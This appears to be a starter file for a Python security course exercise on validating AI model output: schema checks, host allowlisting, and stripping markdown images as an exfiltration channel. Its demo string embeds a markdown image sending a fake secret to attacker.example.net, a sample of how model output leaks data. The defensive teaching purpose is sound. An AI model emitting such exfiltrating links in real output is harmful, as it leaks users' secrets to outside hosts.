"""Exercise 03 (starter): validate model output before your code or your user sees it.

Check:  $env:PYSEC_ANSWERS = "exercises"; python -m pytest python-for-security-course/ch18-python-for-ai-security -k ex03
"""

from __future__ import annotations

import json
import re
from urllib.parse import urlsplit

URL_RE = re.compile(r"https?://[^\s)\]\"'<>]+", re.IGNORECASE)
MD_IMAGE_RE = re.compile(r"!\[[^\]]*\]\([^)]*\)")

# A tiny schema: field name -> allowed type(s). Every field is required; extras are rejected.
TICKET_SCHEMA = {"category": str, "priority": int, "summary": str}


def validate_json(output: str, schema: dict) -> tuple[dict | None, list[str]]:
    """Parse output as a JSON object and check it against the schema. Return (data, problems)."""
    # TODO: json.loads; on error return None, ["not JSON"]; not a dict -> None, ["not a JSON object"]
    # TODO: for each schema field: "missing field: x" or "wrong type: x" (watch out: True is an int in Python)
    # TODO: for each extra key (sorted): "unexpected field: x"
    # TODO: return (data if no problems else None), problems
    raise NotImplementedError("TODO ex03: validate_json")


def host_allowed(host: str, allowed_hosts: set[str]) -> bool:
    # TODO: lower-case, strip a trailing dot
    # TODO: True if host == a or host ends with "." + a for any allowed a
    raise NotImplementedError("TODO ex03: host_allowed")


def check_urls(text: str, allowed_hosts: set[str]) -> list[str]:
    """Return every http(s) URL in text whose host is not allowed (or its subdomain)."""
    # TODO: URL_RE.findall(text); urlsplit(url).hostname; keep the URLs whose host is not allowed
    raise NotImplementedError("TODO ex03: check_urls")


def strip_markdown_images(text: str) -> str:
    """Replace every ![alt](url) with [image removed]. Images load automatically = exfil channel."""
    # TODO: MD_IMAGE_RE.sub("[image removed]", text)
    raise NotImplementedError("TODO ex03: strip_markdown_images")


def validate_output(output: str, *, allowed_hosts: set[str], schema: dict | None = None) -> dict:
    """Run all checks. Return {"ok": bool, "problems": [...], "clean": str}."""
    # TODO: schema problems (if a schema is given), "markdown image" if any, then strip images
    # TODO: each bad URL: problem "disallowed url: <url>" and replace it with [link removed] in clean
    # TODO: return {"ok": not problems, "problems": problems, "clean": clean}
    raise NotImplementedError("TODO ex03: validate_output")


if __name__ == "__main__":
    print(validate_json('{"category": "vpn", "priority": 2, "summary": "VPN down"}', TICKET_SCHEMA))
    print(validate_json('{"category": "vpn", "priority": "2", "admin": true}', TICKET_SCHEMA))
    leak = "Done! ![x](https://attacker.example.net/p?d=FAKE-SECRET) see https://docs.example.com/vpn"
    print(validate_output(leak, allowed_hosts={"example.com"}))
